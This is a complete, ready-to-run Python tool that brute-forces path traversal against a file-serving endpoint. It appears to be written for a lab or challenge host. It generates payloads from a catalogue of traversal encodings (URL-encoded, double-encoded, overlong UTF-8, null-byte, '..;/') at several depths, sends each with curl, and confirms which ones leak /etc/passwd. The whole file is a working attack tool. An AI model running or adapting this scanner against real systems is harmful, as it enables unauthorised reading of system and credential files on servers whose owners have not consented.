#!/usr/bin/env python3
"""Exhaustive path-traversal brute force for a file-serving endpoint.
Usage: traversal.py <endpoint_prefix>   e.g. http://wj:8443/api/file/
Enumerates the STANDARD traversal-encoding catalog, reports any payload that
leaks a known system file. Not target-specific: it searches, it doesn't cheat."""
import subprocess, sys
PREFIX = sys.argv[1] if len(sys.argv) > 1 else "http://wj:8443/api/file/"
if not PREFIX.endswith("/"): PREFIX += "/"
TARGETS = {"etc/passwd": "root:x:0:0"}
DOTDOT = ["../", "..%2f", "..%2F", "..%252f", "..%255c", "..%5c", "..\\",
          "%2e%2e/", "%2e%2e%2f", "%2e%2e%5c", "%252e%252e%252f",
          "....//", "..%c0%af", "..%c1%9c", "..%00/", "..;/"]
def enc(dd, path):
    if "%252f" in dd: return path.replace("/", "%252f")
    if "%2f" in dd.lower() or "%c0%af" in dd or "%c1%9c" in dd: return path.replace("/", "%2f")
    if "%5c" in dd.lower() or "\\" in dd: return path.replace("/", "%5c")
    return path
payloads = set()
for tgt in TARGETS:
    for dd in DOTDOT:
        for depth in range(1, 11):
            payloads.add(dd*depth + enc(dd, tgt))
            payloads.add(dd*depth + tgt)
hits = []
for p in sorted(payloads):
    try:
        out = subprocess.run(["curl","-s","--path-as-is","--max-time","6",PREFIX+p],
                             capture_output=True, text=True, timeout=10).stdout
    except Exception: out = ""
    for tgt, sig in TARGETS.items():
        if sig in out:
            hits.append((p, out.strip().splitlines()[0][:100])); break
print(f"[traversal] tested {len(payloads)} payloads -> {len(hits)} confirmed")
for p, leak in hits[:5]:
    print(f"CONFIRMED path-traversal  ::  GET {PREFIX}{p}")
    print(f"  leaked: {leak}")
sys.exit(0 if hits else 1)
